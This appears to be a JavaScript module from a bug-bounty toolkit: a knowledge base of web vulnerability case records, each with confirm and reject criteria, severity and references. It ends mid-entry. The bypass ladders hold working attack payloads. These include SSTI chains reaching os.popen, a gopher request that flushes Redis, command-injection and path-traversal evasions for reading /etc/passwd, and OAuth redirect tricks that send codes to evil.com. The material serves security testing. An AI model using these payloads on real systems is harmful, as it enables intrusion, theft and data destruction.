'use strict';

/**
 * NEXUS-BOUNTY :: writeup knowledge base
 * ---------------------------------------------------------------------------
 * The payload forge answers "what strings exist". The family scripts answer
 * "does this endpoint react". Neither answers the question that actually
 * decides a triager's verdict: *which case is this, what is the proof, and
 * what does the bypass look like when the obvious payload is filtered.*
 *
 * This module is that third layer. Every entry is a case record:
 *
 *   id          stable identity, matches a hunt family where one exists
 *   class       the weakness class (CWE-anchored)
 *   severity    the severity the case typically *pays* at, not the worst
 *               theoretical outcome. A self-XSS that needs a victim to paste
 *               is Low; the same sink reached cross-user is High.
 *   scenario    when you are looking at this case in a real engagement
 *   confirm     the observation that turns suspicion into a finding
 *   reject      the observation that means "not a finding" - the control
 *   bypass[]    ordered filter-evasion rungs, each with the condition that
 *               selects it. Ordering matters: cheap and honest first.
 *   chains[]    what the case becomes when it lands (severity escalation)
 *   refs[]      public writeups / CVE anchors
 *
 * Two rules this file follows, because a knowledge base that ignores them is
 * how hunters file duplicates:
 *
 *   1. `reject` is mandatory on every entry. A case with no negative control
 *      is a hunch, and hunches are what get closed as "informative".
 *   2. Severity is what the *evidence* supports at the moment of detection.
 *      `chains` is where a Low becomes Critical, and only after the chain is
 *      actually demonstrated.
 *
 * Bypass ladders are ordered by cost, not by cleverness. A 70% bypass that
 * needs no tooling beats a 95% bypass that needs a custom parser, and both
 * beat sending 4,000 requests at a rate-limited target.
 */

/* ------------------------------------------------------------------ *
 * Severity vocabulary
 * ------------------------------------------------------------------ */

const SEVERITY_ORDER = ['Low', 'Med', 'High', 'Critical'];

function severityRank(severity) {
  const at = SEVERITY_ORDER.indexOf(String(severity));
  return at === -1 ? 0 : at;
}

/** Escalate, never demote: a chain is only reported at its demonstrated rung. */
function escalate(from, to) {
  return severityRank(from) >= severityRank(to) ? from : to;
}

/* ------------------------------------------------------------------ *
 * Case records
 * ------------------------------------------------------------------ */

const CASES = [
  /* ---------------------------- access control --------------------------- */
  {
    id: 'idor-cross-account',
    class: 'Broken Object Level Authorization',
    cwe: 'CWE-639',
    severity: 'High',
    scenario:
      'An authenticated API returns an object by a client-supplied id: /api/orders/1042, '
      + '?invoice_id=., a GraphQL node(id:). You hold two accounts on the same tenant, '
      + 'or one account and a second registration.',
    confirm:
      'Account B receives object 1042 and the body carries values that exist only in '
      + "account A's object - a marker, an email, an internal note.",
    reject:
      'A catch-all router that answers 200 to a fabricated id with the same generic page. '
      + 'Test id 999999999 with the attacker identity first; if it returns the same body, '
      + 'the route proves nothing.',
    bypass: [
      { when: 'the id is validated as an integer', do: 'try a neighbouring id, then a u64 wrap (0, -1, 2147483648)' },
      { when: 'the object is reached through a nested path', do: 'keep the parent owned by the attacker and swap only the child: /users/me/orders/<victim-id>' },
      { when: 'the id is a uuid and unguessable', do: 'look for a listing endpoint that leaks uuids, then re-test object access' },
      { when: 'GraphQL node() is gated', do: 'ask for the same object through an alias the schema exposes: {a:order(id:1042){...}}' },
    ],
    chains: [
      { to: 'Critical', how: 'the leaked object contains a privileged field (role, tenant_id, api_key) that you then use' },
      { to: 'High', how: 'mass sequential enumeration of the whole id space returns other tenants' },
    ],
    refs: [
      'HackerOne #3382343 - Nextcloud OOO API: any authenticated user reads other users\' absence data',
      'HackerOne #3154983 - IDOR account deletion via session mishandling',
      'HackerOne 9th Hacker-Powered Security Report (2025/2026): IDOR $7.61M across 6,016 valid reports, reports +29% YoY; Improper Access Control $8.80M across 8,787 valid reports',
    ],
  },

  {
    id: 'idor-mass-enumeration',
    class: 'Broken Object Level Authorization (enumerable)',
    cwe: 'CWE-639',
    severity: 'High',
    scenario:
      'Same as idor-cross-account, but the id is a dense integer and the endpoint answers '
      + 'fast enough that a range walk is realistic.',
    confirm:
      'A documented sample of the range (say 200 ids) returns K other users\' records, '
      + 'with a per-object marker proving they are not all the same record.',
    reject:
      'Every id returns 200 with an empty body or the same skeleton. Empty is not access.',
    bypass: [
      { when: 'rate limited per IP', do: 'spread the walk over the session\'s allowed rate and stop at the first confirmed leak; do not enumerate what you cannot report' },
      { when: 'the list endpoint paginates', do: 'walk the listing cursor instead of the id space - same evidence, fewer requests' },
    ],
    chains: [
      { to: 'Critical', how: 'the leaked records carry PII or auth material (password hash, reset token, session)' },
    ],
    refs: ['HackerOne IDOR top reports: PayPal business users, $10,500'],
  },

  {
    id: 'bola-graphql-alias',
    class: 'Broken Object Level Authorization via GraphQL aliases',
    cwe: 'CWE-639',
    severity: 'High',
    scenario:
      'A GraphQL endpoint resolves node(id:) or a singular field, but the resolver checks '
      + 'auth at the query root and not per node.',
    confirm:
      'One query returns two aliases for two different ids and both bodies carry distinct '
      + 'owner markers.',
    reject:
      'Introspection disabled AND the alias returns null for the foreign id - that is an '
      + 'enforced ownership check, not a bypass to hunt further.',
    bypass: [
      { when: 'aliases are capped', do: 'batch across queries; the cap is per document, not per session' },
      { when: 'node() is patched', do: 'try a type-specific singular field the schema still exposes' },
    ],
    chains: [{ to: 'Critical', how: 'the aliased read returns a token or role field usable to escalate' }],
    refs: ['GraphQL BOLA is the dominant API bounty class in 2025 disclosures'],
  },

  {
    id: 'mass-assignment',
    class: 'Mass assignment / autobinding',
    cwe: 'CWE-915',
    severity: 'High',
    scenario:
      'A profile or signup endpoint accepts a JSON body and persists it onto a model '
      + '(PATCH /api/users/me, PUT /api/profile).',
    confirm:
      'Adding role/is_admin/tenant_id/verified changes the stored value - read it back on a '
      + 'follow-up request, never trust the write response alone.',
    reject:
      'The field is silently dropped and the read-back is unchanged. A 200 is not a finding.',
    bypass: [
      { when: 'the field is filtered by name', do: 'try the framework\'s nested form ({"user":{"role":"admin"}}), the alias (is_admin), and the case variant (Role)' },
      { when: 'the write is filtered but the read is not', do: 'mass-assign through a related object (invite, team member) that inherits the field' },
    ],
    chains: [{ to: 'Critical', how: 'role or tenant_id lands and the admin surface is reachable' }],
    refs: ['HackerOne: mass assignment to admin is a recurring Critical'],
  },

  {
    id: 'jwt-alg-confusion',
    class: 'JWT algorithm confusion',
    cwe: 'CWE-347',
    severity: 'Critical',
    scenario:
      'The app exposes a JWKS (RS256) and the verifier does not pin the algorithm.',
    confirm:
      'A token signed HS256 with the *public key bytes as the secret* is accepted by a '
      + 'protected endpoint.',
    reject:
      'The verifier rejects with a signature error AND a token signed with the correct key '
      + 'is accepted - that proves verification runs, so this is a clean negative.',
    bypass: [
      { when: 'alg is pinned', do: 'try kid injection (jwt-kid) and the jku/x5u header instead' },
      { when: 'the key is not directly available', do: 'fetch /.well-known/jwks.json and reconstruct the PEM from n/e' },
    ],
    chains: [{ to: 'Critical', how: 'forge an admin claim and reach the admin API' }],
    refs: ['CVE-2025-55315 family: auth parsing flaws paid $10k+'],
  },

  /* ------------------------------- injection ----------------------------- */
  {
    id: 'sqli-error',
    class: 'SQL injection (error-based)',
    cwe: 'CWE-89',
    severity: 'High',
    scenario:
      'A parameter reaches a query and the driver leaks the error text (MySQL, MSSQL, '
      + 'Postgres) or a stack trace.',
    confirm:
      'A quoted input produces a driver error that is absent for the escaped input, and the '
      + 'error names the DBMS.',
    reject:
      'The error is a generic 500 with no DBMS string, or it also appears for a benign '
      + 'quote in a static page - that is a WAF page or a framework error, not SQLi.',
    bypass: [
      { when: 'the quote is filtered', do: 'switch to numeric context: 1 OR 1=1, 1) OR (1=1, and comment out the tail with -- - or #' },
      { when: 'keywords are blocked', do: 'inline comment split: UN/**/ION SEL/**/ECT; case mix; hex literal 0x61646d696e' },
      { when: 'the WAF inspects the body', do: 'move the payload to a header the app reads (X-Forwarded-For, User-Agent) if it is logged into the query' },
      { when: 'only time is observable', do: 'switch to blind: SLEEP(5), pg_sleep(5), WAITFOR DELAY \'0:0:5\'' },
    ],
    chains: [
      { to: 'Critical', how: 'UNION read of the users table, or file read/write via LOAD_FILE / INTO OUTFILE' },
    ],
    refs: ['PortSwigger: SQLi remains the highest-payout injection class after access control'],
  },

  {
    id: 'sqli-time-blind',
    class: 'SQL injection (blind, time-based)',
    cwe: 'CWE-89',
    severity: 'High',
    scenario:
      'No error text and no boolean differential is visible, but the response time is '
      + 'stable enough to measure.',
    confirm:
      'A conditional sleep fires only when the injected predicate is true, repeated 3x with '
      + 'a matching baseline and a false predicate.',
    reject:
      'The delay is the same for true and false predicates, or the baseline itself is noisy. '
      + 'Measure the baseline 5x before claiming anything.',
    bypass: [
      { when: 'sleep is blocked', do: 'use a heavy query (generate_series, a big cross join) or a DNS/HTTP callback where the DBMS allows it' },
      { when: 'the response is cached', do: 'add a cache-buster parameter so the measurement is real' },
    ],
    chains: [{ to: 'Critical', how: 'boolean extraction of a credential or token' }],
    refs: [],
  },

  {
    id: 'ssrf-cloud-metadata',
    class: 'SSRF to cloud metadata',
    cwe: 'CWE-918',
    severity: 'High',
    scenario:
      'Any server-side fetch: URL fields, webhooks, PDF/image renderers, OAuth .well-known '
      + 'pulls, SVG/XML parsers, X-Forwarded-Host.',
    confirm:
      'The response body contains IMDS content (ami-id, instance-id, AccessKeyId), or an '
      + 'out-of-band callback arrives from the server IP rather than yours.',
    reject:
      'The fetch is performed by your browser, not the server (the callback IP is yours). '
      + 'Always confirm the source IP before escalating.',
    bypass: [
      { when: '127.0.0.1 is blocked', do: '2148434433 (decimal), 0x7f000001 (hex), 0177.0.0.1 (octal), [::1], [::ffff:127.0.0.1], 127.1' },
      { when: 'the host is checked against a denylist', do: '127.0.0.1.nip.io, a DNS name you control that resolves to the target, or a redirect from an allowed host' },
      { when: 'the URL must be https and on an allowlist', do: 'use an open redirect on the allowlisted host as the pivot' },
      { when: 'IMDSv2 is enforced', do: 'the SSRF must support PUT (webhook, gopher://); GET-only cannot pass the token step' },
      { when: 'gopher is available', do: 'gopher://127.0.0.1:6379/_*1%0d%0a$8%0d%0aflushall%0d%0a to hit Redis directly' },
    ],
    chains: [
      { to: 'Critical', how: 'IAM credentials from IMDS are used against the cloud API (sts get-caller-identity, then s3/iam enumeration)' },
    ],
    refs: [
      'AWS IMDSv1: /latest/meta-data/iam/security-credentials/<role> returns keys',
      'Azure requires the Metadata: true header; GCP requires Metadata-Flavor: Google',
    ],
  },

  {
    id: 'ssrf-blind',
    class: 'Blind SSRF',
    cwe: 'CWE-918',
    severity: 'Med',
    scenario:
      'The server fetches your URL but the response is never returned to you.',
    confirm:
      'An out-of-band callback lands from the server IP, and timing/error differences let '
      + 'you distinguish open from closed internal ports.',
    reject:
      'Only a DNS lookup with no HTTP request - that may be a resolver, not the app.',
    bypass: [
      { when: 'no collaborator domain', do: 'use a VPS you control with a unique path per probe, and read the access log' },
      { when: 'egress is filtered', do: 'probe the internal ranges directly and use response timing as the channel' },
    ],
    chains: [
      { to: 'High', how: 'an internal service performs a state change on receipt (Elasticsearch delete-by-query, Redis SLAVEOF)' },
      { to: 'High', how: 'response reflection into an admin log or PDF turns it non-blind' },
    ],
    refs: [],
  },

  {
    id: 'ssti-jinja',
    class: 'Server-side template injection (Jinja2/Flask)',
    cwe: 'CWE-1336',
    severity: 'High',
    scenario:
      'User input is rendered by a template engine: email templates, PDF generators, '
      + 'preview panes, "Hello {{name}}".',
    confirm:
      '{{7*7}} renders 49. Then {{7*\'7\'}} renders 7777777 to prove string multiply (Jinja) '
      + 'versus 49 (Twig arithmetic quirk).',
    reject:
      'The input is echoed literally - that is reflection, not evaluation. Do not confuse '
      + '{{7*7}} appearing in the response body with it being evaluated.',
    bypass: [
      { when: '{{ }} is blocked', do: '{%- if 1 %}...{%- endif %}, or a filter chain {{ "x"|safe }}' },
      { when: "__class__ is blocked", do: "{{ ''['__class__'] }} (bracket access hits __getitem__), {{ ''|attr('__class__') }}" },
      { when: 'quotes are stripped', do: "{{ ''[request.args.x] }} and deliver the keyword as ?x=__class__ - the payload body never contains it" },
      { when: 'underscores are stripped', do: "hex escapes: {{ ''['\\x5f\\x5fclass\\x5f\\x5f'] }}" },
      { when: 'dots are stripped', do: "full bracket path: (((lipsum|attr('__init__'))|attr('__globals__'))|attr('__getitem__'))('os')" },
    ],
    chains: [{ to: 'Critical', how: 'popen/exec reached: {{ cycler.__init__.__globals__.os.popen(\'id\').read() }}' }],
    refs: ['PortSwigger SSTI labs 1-5', '2025: SSTI repeatedly ranked the #1 technique in lab writeups'],
  },

  {
    id: 'ssti-twig',
    class: 'Server-side template injection (Twig/Symfony)',
    cwe: 'CWE-1336',
    severity: 'High',
    scenario: 'PHP/Symfony stack with a Twig render sink.',
    confirm: '{{7*7}} renders 49 and {{7*\'7\'}} renders 49 as well (Twig coerces).',
    reject: 'Output is escaped and literal.',
    bypass: [
      { when: 'system is blocked', do: "{{['id']|filter('sys'~'tem')}} - string concat defeats a raw-source regex" },
      { when: 'filter is unavailable', do: "{{ _self.env.registerUndefinedFilterCallback('exec') }}{{ _self.env.getFilter('id') }}" },
      { when: 'quotes are blocked', do: "{{['id']|filter('\\x73ystem')}}" },
    ],
    chains: [{ to: 'Critical', how: 'command execution confirmed by a unique marker in output' }],
    refs: [],
  },

  {
    id: 'xss-reflected',
    class: 'Reflected XSS',
    cwe: 'CWE-79',
    severity: 'Med',
    scenario:
      'A parameter is echoed into an HTML body, an attribute, a script block, or a '
      + 'JSON response consumed by the client.',
    confirm:
      'The payload executes in a real browser context with the target origin - not just '
      + 'appearing unencoded in the HTML source.',
    reject:
      'The value is HTML-encoded in the body but you only searched for the raw string. '
      + 'Check the parsed DOM, not the wire bytes.',
    bypass: [
      { when: 'angle brackets are encoded', do: 'break out of an existing attribute: " onmouseover=alert(1) x=", or use an existing handler' },
      { when: 'the sink is inside <script>', do: 'break the string context: </script><svg onload=alert(1)>, or a template literal' },
      { when: 'a keyword filter blocks alert', do: 'use top["al"+"ert"](1), confirm(1), or a fetch() to your collector' },
      { when: 'the WAF inspects the parameter', do: 'move the payload into a header the app reflects (Referer, X-Forwarded-Host, User-Agent)' },
      { when: 'CSP blocks inline', do: 'look for an allowed CDN host and a JSONP endpoint; CSP with a wildcard is not a mitigation' },
    ],
    chains: [
      { to: 'High', how: 'the reflected value reaches an authenticated admin surface (stored in a log viewer, support panel)' },
      { to: 'High', how: 'session theft is possible and the cookie lacks HttpOnly' },
    ],
    refs: ['Self-XSS escalated to reflected via a WAF bypass - infosecwriteups 2026'],
  },

  {
    id: 'xss-stored',
    class: 'Stored XSS',
    cwe: 'CWE-79',
    severity: 'High',
    scenario:
      'A value persists and is rendered to another user: profile fields, comments, '
      + 'filenames, support tickets, uploaded SVG.',
    confirm:
      'A *second* account (or an unauthenticated view) renders and executes the payload. '
      + 'Self-only execution is Self-XSS and pays nothing.',
    reject:
      'Only you can see the value. That is Self-XSS - report it only with a demonstrated '
      + 'cross-user path.',
    bypass: [
      { when: 'the field is sanitised on write', do: 'sanitise-bypass shapes: <svg><animate onbegin=...>, <details open ontoggle=...>' },
      { when: 'the field is sanitised on read', do: 'find a second sink that renders the same stored value (email, PDF, admin export)' },
      { when: 'file upload is involved', do: 'upload an SVG with a script and fetch it with the image/svg+xml content type' },
    ],
    chains: [
      { to: 'Critical', how: 'the payload runs in an admin session and performs a privileged action (create user, change email)' },
    ],
    refs: [],
  },

  {
    id: 'cmdi',
    class: 'OS command injection',
    cwe: 'CWE-78',
    severity: 'Critical',
    scenario:
      'A parameter feeds a shell: ping/traceroute panels, image converters, backup names, '
      + 'PDF/ffmpeg pipelines, host/ip fields.',
    confirm:
      'Command output appears in the response (uid=, gid=, hostname), or an out-of-band '
      + 'callback fires with a unique marker.',
    reject:
      'A delay that also happens with a malformed but non-injecting input - that is a slow '
      + 'backend, not injection.',
    bypass: [
      { when: 'spaces are blocked', do: '${IFS}, $IFS$9, <, %09, {cat,/etc/passwd}' },
      { when: 'the shell metachar is filtered', do: 'swap operator: ; | || && ` $() and newline (%0a)' },
      { when: 'the keyword is blocked', do: "string split: /bin/c'a't, wh''oami, $(printf \\\\x69\\\\x64)" },
      { when: 'output is not returned', do: 'out-of-band: curl to your collector, or write to a web-readable path' },
    ],
    chains: [{ to: 'Critical', how: 'reverse shell or credential read from the host' }],
    refs: [],
  },

  {
    id: 'lfi-traversal',
    class: 'Path traversal / LFI',
    cwe: 'CWE-22',
    severity: 'High',
    scenario:
      'A file parameter: ?file=, ?page=, ?template=, download endpoints, avatar paths.',
    confirm:
      'A known file marker appears: root:x:0:0 for /etc/passwd, [extensions] for win.ini, '
      + 'or base64 PHP source for the php://filter read.',
    reject:
      'The app returns its own 404 page with the filename echoed - that is reflection.',
    bypass: [
      { when: '../ is stripped', do: '....//, ..%2f, %2e%2e%2f, ..;/ and double encoding %252e%252e%252f' },
      { when: 'a prefix is forced', do: 'absolute path, or a null byte where the runtime is old enough (%00)' },
      { when: 'only PHP is readable', do: 'php://filter/convert.base64-encode/resource=index.php to exfiltrate source' },
      { when: 'the extension is appended', do: 'trailing dot/slash tricks, or a wrapper that ignores the suffix' },
    ],
    chains: [{ to: 'Critical', how: 'log poisoning to RCE, or a config file with credentials' }],
    refs: [],
  },

  {
    id: 'xxe',
    class: 'XML external entity',
    cwe: 'CWE-611',
    severity: 'High',
    scenario:
      'An endpoint parses XML: SOAP, SAML, DOCX/XLSX upload, SVG, RSS import.',
    confirm:
      'An external entity resolves: the file content appears in the response, or an '
      + 'out-of-band fetch from the parser fires.',
    reject:
      'The parser rejects the DOCTYPE outright - that is a secure configuration, a clean negative.',
    bypass: [
      { when: 'DOCTYPE is filtered by a string match', do: 'parameter entities, or UTF-16/UTF-7 encoding of the document' },
      { when: 'external entities are disabled but the parser still resolves', do: 'XInclude: <xi:include href="file:///etc/passwd"/>' },
      { when: 'only out-of-band is possible', do: 'an external DTD on your server that reads the file into a parameter entity' },
    ],
    chains: [{ to: 'Critical', how: 'SSRF from the parser to IMDS, or file read of a key material' }],
    refs: [],
  },

  {
    id: 'request-smuggling',
    class: 'HTTP request smuggling / desync',
    cwe: 'CWE-444',
    severity: 'Critical',
    scenario:
      'A CDN or reverse proxy in front of an origin, especially where HTTP/2 is downgraded '
      + 'to HTTP/1.1 at the edge.',
    confirm:
      'A timing differential (the backend waits for a chunk that never arrives) or a '
      + 'response that belongs to a *different* request than the one sent.',
    reject:
      'Both probes return at baseline speed with no differential - that is the negative. '
      + 'A fast 400 on both is also a negative, not a partial win.',
    bypass: [
      { when: 'CL.TE is rejected', do: 'try TE.CL, then TE.TE with an obfuscated header (Transfer-Encoding: xchunked, Transfer-Encoding : chunked, tab/space variants)' },
      { when: 'the edge is HTTP/2', do: 'H2.CL and H2.TE: inject a Content-Length or Transfer-Encoding inside the H2 headers' },
      { when: 'both are rejected cleanly', do: 'move to client-side desync (CSD): a redirect or a browser request that leaves the connection desynced' },
    ],
    chains: [
      { to: 'Critical', how: 'capture another user\'s request including their session cookie' },
      { to: 'Critical', how: 'poison the cache so the next visitor receives your response' },
    ],
    refs: [
      'CVE-2025-55315 - ASP.NET Core Kestrel smuggling, $10,000 from Microsoft',
      '2025: one desync class compromised Cloudflare, Akamai, ASP.NET and Netlify',
      'James Kettle, "HTTP/1.1 must die" - Black Hat/DEF CON 2025',
    ],
  },

  {
    id: 'cache-poisoning',
    class: 'Web cache poisoning',
    cwe: 'CWE-444',
    severity: 'High',
    scenario:
      'A CDN in front of an app that reflects an unkeyed input (header, query param) into '
      + 'the cached response.',
    confirm:
      'A poisoned response is served to a *second, clean* request, evidenced by the cache '
      + 'HIT header and the injected content.',
    reject:
      'Only your own request shows the injection and the next request is clean - the input '
      + 'is keyed, so it is not poisonable.',
    bypass: [
      { when: 'the obvious header is keyed', do: 'find an unkeyed one: X-Forwarded-Host, X-Host, X-Original-URL, X-Rewrite-URL' },
      { when: 'the cache normalises the path', do: 'use a cache-buster that survives normalisation (a static extension, a query param the cache ignores but the app reads)' },
      { when: 'responses are not cached for you', do: 'check for a cache-deception shape: a private response served without a cookie' },
    ],
    chains: [{ to: 'Critical', how: 'the poisoned body runs script in every visitor\'s session' }],
    refs: ['cache-deception: private marker without a cookie plus a HIT'],
  },

  {
    id: 'host-header-injection',
    class: 'Host header injection',
    cwe: 'CWE-644',
    severity: 'Med',
    scenario:
      'Password reset links, absolute URLs, or routing built from the Host / '
      + 'X-Forwarded-Host header.',
    confirm:
      'A reset email (or the response) contains your attacker host. For a reset link that '
      + 'is a High, because the token goes to you.',
    reject:
      'The header is ignored and the canonical host appears in every generated link.',
    bypass: [
      { when: 'Host is validated', do: 'duplicate the header, or use X-Forwarded-Host / X-Forwarded-Server / X-Original-Host' },
      { when: 'the port is part of the check', do: 'append :443 or a trailing dot (target.com.) to defeat a suffix match' },
    ],
    chains: [{ to: 'High', how: 'password-reset poisoning: the victim clicks a link that sends your token' }],
    refs: ['reset-poisoning template: reset link built from X-Forwarded-Host'],
  },

  {
    id: 'oauth-redirect',
    class: 'OAuth redirect_uri bypass',
    cwe: 'CWE-601',
    severity: 'High',
    scenario: 'An OAuth authorize endpoint with a redirect_uri allowlist.',
    confirm:
      'A 3xx to your host carrying ?code= - the authorization code lands where you control it.',
    reject:
      'The endpoint rejects the mismatched redirect with an error page and no code.',
    bypass: [
      { when: 'prefix matching is used', do: 'https://target.com.evil.com, https://target.com@evil.com' },
      { when: 'the path is matched loosely', do: 'https://target.com/callback/../../evil' },
      { when: 'only the host is checked', do: 'an open redirect on the allowlisted host as the pivot' },
      { when: 'state is enforced', do: 'loginfat CSRF is dead; switch to the code-interception shape above' },
    ],
    chains: [{ to: 'Critical', how: 'the code is exchanged for a session and account takeover is demonstrated' }],
    refs: [],
  },

  {
    id: 'cors-misconfig',
    class: 'CORS origin reflection with credentials',
    cwe: 'CWE-942',
    severity: 'High',
    scenario: 'API endpoints that answer with Access-Control-Allow-Origin.',
    confirm:
      'ACAO reflects your arbitrary origin AND Access-Control-Allow-Credentials: true, and a '
      + 'credentialed read returns private data.',
    reject:
      'ACAO reflects an origin but credentials are false, or the reflected origin must be a '
      + 'subdomain you cannot control. A wildcard without credentials is not exploitable.',
    bypass: [
      { when: 'only subdomains are reflected', do: 'find a subdomain takeover or an open redirect on an allowed subdomain' },
      { when: 'the origin is validated by regex', do: 'target.com.evil.com, or a null origin via a sandboxed iframe' },
    ],
    chains: [{ to: 'High', how: 'a victim visits your page and their profile JSON is read cross-origin' }],
    refs: [],
  },

  {
    id: 'default-creds',
    class: 'Default / weak credentials',
    cwe: 'CWE-1392',
    severity: 'High',
    scenario: 'Admin panels, CI, Grafana/Kibana/Jenkins, IoT, internal tooling.',
    confirm:
      'A documented default pair authenticates and the session reaches a privileged view.',
    reject:
      'The login page answers 200 to everything (a client-side form) - confirm the session '
      + 'actually carries authority before calling it a finding.',
    bypass: [
      { when: 'the login is rate limited', do: 'try the vendor\'s documented defaults only; do not spray a production login' },
      { when: 'the panel is behind SSO', do: 'look for a local-auth endpoint (/login/local, /api/v1/login) still enabled' },
    ],
    chains: [{ to: 'Critical', how: 'the panel runs commands or reads the datastore' }],
    refs: [],
  },

  {
    id: '403-bypass',
    class: 'Authorization bypass via path normalisation',
    cwe: 'CWE-863',
    severity: 'High',
    scenario:
      'An admin path returns 403 but the route exists; a proxy or framework normalises paths '
      + 'differently from the authorizer.',
    confirm:
      'A path variant returns 200 with the protected content, or the same content with a '
      + 'different status.',
    reject:
      'Every variant returns the same 403 body - the rule is enforced upstream, a clean negative.',
    bypass: [
      { when: 'the WAF matches the literal path', do: '/admin/., /admin//, /./admin, /%2e/admin, /admin%2f, /ADMIN' },
      { when: 'headers are trusted', do: 'X-Original-URL: /admin, X-Rewrite-URL: /admin, X-Forwarded-For: 127.0.0.1' },
      { when: 'the method is checked', do: 'POST/PUT/TRACE/PATCH on the same path; override with X-HTTP-Method-Override' },
    ],
    chains: [{ to: 'Critical', how: 'the reachable admin action is a user create or a config write' }],
    refs: ['nextjs-middleware-bypass: 403 to 200 with the loop header'],
  },

  {
    id: 'prototype-pollution',
    class: 'Prototype pollution',
    cwe: 'CWE-1321',
    severity: 'High',
    scenario: 'A Node app that deep-merges JSON from the client (config, profile, filters).',
    confirm:
      'A follow-up request observes the polluted property (isAdmin true, a changed default), '
      + 'not just that the merge accepted __proto__.',
    reject:
      'The payload is stored verbatim as a key but nothing downstream changes - no gadget, no finding.',
    bypass: [
      { when: '__proto__ is filtered', do: 'use constructor.prototype, or a nested path that the merge walks into' },
      { when: 'the merge is shallow', do: 'find a nested object the app merges (options, headers, query)' },
    ],
    chains: [{ to: 'Critical', how: 'a gadget turns the polluted property into RCE (child_process spawn options)' }],
    refs: [],
  },

  {
    id: 'deserialization',
    class: 'Insecure deserialization',
    cwe: 'CWE-502',
    severity: 'Critical',
    scenario:
      'Java (ViewState, Spring, Commons), PHP (unserialize), Python (pickle), .NET '
      + '(BinaryFormatter), Node (node-serialize).',
    confirm:
      'A crafted blob produces a callback or a marker. Blind is the normal case: use a '
      + 'DNS/HTTP gadget.',
    reject:
      'The endpoint rejects the blob before any deserialization (a signature check) - that '
      + 'is a clean negative.',
    bypass: [
      { when: 'a signature is required', do: 'look for the key leak (machineKey in config, a debug endpoint), or a different sink' },
      { when: 'the class allowlist blocks your gadget', do: 'enumerate the available libraries and pick another gadget chain' },
    ],
    chains: [{ to: 'Critical', how: 'the gadget runs a command' }],
    refs: ['ViewState deserialization remains a top .NET bounty class'],
  },

  /* --------------------------- lesser-paying but common ------------------ */
  {
    id: 'open-redirect',
    class: 'Open redirect',
    cwe: 'CWE-601',
    severity: 'Low',
    scenario: '?next=, ?return=, ?redirect=, SSO continue URLs, logout redirects.',
    confirm: 'A 3xx Location leaves the target origin and lands on a host you control.',
    reject:
      'The redirect is refused or the destination is constrained to a relative path. A '
      + 'relative redirect is not open.',
    bypass: [
      { when: 'the host must match', do: '//evil.com, https:evil.com, https://target.com@evil.com, /\\evil.com' },
      { when: 'a leading slash is required', do: '///evil.com, /\t/evil.com (tab), /%09/evil.com' },
    ],
    chains: [{ to: 'High', how: 'chained with an OAuth code or a password-reset token - that is where the money is' }],
    refs: [],
  },

  {
    id: 'clickjacking',
    class: 'Clickjacking',
    cwe: 'CWE-1021',
    severity: 'Low',
    scenario: 'A sensitive action page with no X-Frame-Options and no CSP frame-ancestors.',
    confirm:
      'The page renders inside an iframe on your origin AND the framed action is state-changing.',
    reject:
      'A frame-ancestors directive blocks it, or the action needs a re-auth the attacker cannot supply.',
    bypass: [
      { when: 'XFO is SAMEORIGIN', do: 'a subdomain you control, or a same-site takeover' },
      { when: 'CSP has frame-ancestors', do: 'look for a path that skips the header (a static asset, an error page)' },
    ],
    chains: [{ to: 'High', how: 'the framed action is an email change or a fund transfer' }],
    refs: [],
  },

  {
    id: 'security-headers',
    class: 'Missing security headers',
    cwe: 'CWE-693',
    severity: 'Low',
    scenario: 'Baseline hygiene review.',
    confirm: 'A header is absent on the page that needs it (HSTS, CSP, XFO).',
    reject:
      'A header is missing on a static asset page that carries no session. Report it as '
      + 'hardening only, never as a vulnerability, and expect it to be closed as informational.',
    bypass: [],
    chains: [],
    refs: ['Missing headers alone are typically informational; pair with a real sink'],
  },

  /* ------------------------- second library pass ------------------------- *
   * The first 28 cases were the classes that pay. These 12 are the classes
   * that *look* like they pay and get closed, plus the four that convert a
   * cheap bug into an account takeover. Every one carries an FP note, because
   * the difference between a $500 and a $0 on these is entirely evidentiary.
   * --------------------------------------------------------------------- */

  {
    id: 'csrf-state-change',
    class: 'Cross-site request forgery on a state-changing action',
    cwe: 'CWE-352',
    severity: 'Med',
    scenario:
      'A POST/PUT/DELETE that changes account state (email, password, MFA, payout '
      + 'account, API key) and rides the session cookie: no anti-CSRF token, no '
      + 'Origin/Referer check, cookie without SameSite.',
    confirm:
      'A cross-site form post (or a fetch from another origin, for the no-cookie '
      + 'variant) performs the change, and a follow-up read shows the new value.',
    reject:
      'The action is logout, a newsletter subscribe, or anything a victim would not '
      + 'notice being wrong - HackerOne core ineligible. Also invalid: the cookie is '
      + 'SameSite=Strict/Lax and the endpoint refuses a cross-site POST.',
    bypass: [
      { when: 'no token is present at all', do: 'ship a one-field auto-submitting form; the browser attaches the cookie and the endpoint never asks for proof of intent' },
      { when: 'a token exists but is not bound to the session', do: 'fetch the form as the attacker, then reuse that token value in the victim-forging page - an unbound token is no token' },
      { when: 'SameSite=Lax blocks cross-site POST', do: 'look for a GET-triggered state change on the same site (Lax sends cookies on top-level GET navigation)' },
      { when: 'an Origin check exists', do: 'test a null Origin (sandboxed iframe), a same-site subdomain you control, and a missing Origin header from a non-browser client' },
    ],
    chains: [
      { to: 'High', how: 'the change is the account email or password - that is account takeover, not CSRF' },
      { to: 'Critical', how: 'the change grants an OAuth app, adds an admin, or moves funds' },
    ],
    refs: [
      'HackerOne core ineligible: CSRF on a form with no sensitive action (logout) is invalid',
      'PortSwigger: SameSite bypass via client-side redirect and via GET-based state change',
    ],
  },

  {
    id: 'account-takeover-reset',
    class: 'Password-reset takeover (token or host)',
    cwe: 'CWE-640',
    severity: 'Critical',
    scenario:
      'A reset flow that either leaks the token (response body, Referer, a cacheable '
      + 'page, a host-header-built link) or accepts a token that is not bound to the '
      + 'account it was issued for.',
    confirm:
      'A second account completes the reset for the first account, or the token is '
      + 'readable by an unauthenticated party, and the resulting session is the '
      + 'victim\'s.',
    reject:
      'The token is single-use, bound to the user, expires in minutes and is only '
      + 'delivered out of band. A reset mail that lands in the attacker\'s own inbox '
      + 'for the attacker\'s own account proves nothing.',
    bypass: [
      { when: 'the link is built from the Host header', do: 'send X-Forwarded-Host / an absolute request line; if the mail body echoes your host, the token goes to you' },
      { when: 'the token is in the URL and the page loads third-party assets', do: 'read it out of the Referer on your own origin' },
      { when: 'the reset page is cacheable', do: 'cache-deception: /reset?token=... with a .css suffix, then read the cached copy unauthenticated' },
      { when: 'the token is short or numeric', do: 'measure the entropy from two issued tokens before spending requests on a guess' },
    ],
    chains: [
      { to: 'Critical', how: 'the reset also signs the attacker in, which is the takeover itself' },
